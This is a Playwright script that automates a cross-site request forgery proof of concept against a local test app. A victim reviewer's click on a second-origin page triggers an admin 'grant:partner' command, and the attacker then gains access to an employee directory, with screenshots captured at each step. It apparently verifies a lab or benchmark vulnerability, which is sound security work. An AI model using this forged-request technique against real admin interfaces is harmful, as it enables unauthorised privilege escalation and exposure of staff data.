import { chromium } from 'playwright';
import fs from 'node:fs';
import path from 'node:path';

const out = process.env.OUTPUT_DIR;
if (!out) throw new Error('OUTPUT_DIR is required');
fs.mkdirSync(out, { recursive: true });
const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const attacker = await browser.newContext({ viewport: { width: 1440, height: 900 }, deviceScaleFactor: 1 });
const victim = await browser.newContext({ viewport: { width: 1440, height: 900 }, deviceScaleFactor: 1 });
const attackerPage = await attacker.newPage();
const victimPage = await victim.newPage();

await attackerPage.goto('http://127.0.0.1:5100/login/partner?returnUrl=%2Fdashboard', { waitUntil: 'networkidle' });
await attackerPage.getByText('Not approved', { exact: true }).waitFor();
await attackerPage.screenshot({ path: path.join(out, '01-start.png'), fullPage: true });

await victimPage.goto('http://127.0.0.1:5100/login/reviewer?returnUrl=%2Fdashboard', { waitUntil: 'networkidle' });
await victimPage.goto('http://127.0.0.1:5200/shared/workforce-review', { waitUntil: 'networkidle' });
await victimPage.getByRole('button', { name: 'Open review' }).click();
await victimPage.waitForURL('http://127.0.0.1:5100/admin/access?command=grant:partner');
await victimPage.getByRole('heading', { name: 'Review opened' }).waitFor();

await attackerPage.reload({ waitUntil: 'networkidle' });
await attackerPage.getByText('Approved', { exact: true }).waitFor();
await attackerPage.getByRole('link', { name: 'Open employee directory' }).waitFor();
await attackerPage.screenshot({ path: path.join(out, '02-exploit.png'), fullPage: true });

await attackerPage.getByRole('link', { name: 'Open employee directory' }).click();
await attackerPage.waitForURL('**/directory');
await attackerPage.getByRole('heading', { name: 'Northwind employee directory' }).waitFor();
await attackerPage.getByText('amelia.hart@northwind.test').waitFor();
await attackerPage.screenshot({ path: path.join(out, '03-result.png'), fullPage: true });

fs.writeFileSync(path.join(out, 'attacker-final.html'), await attackerPage.content());
await browser.close();
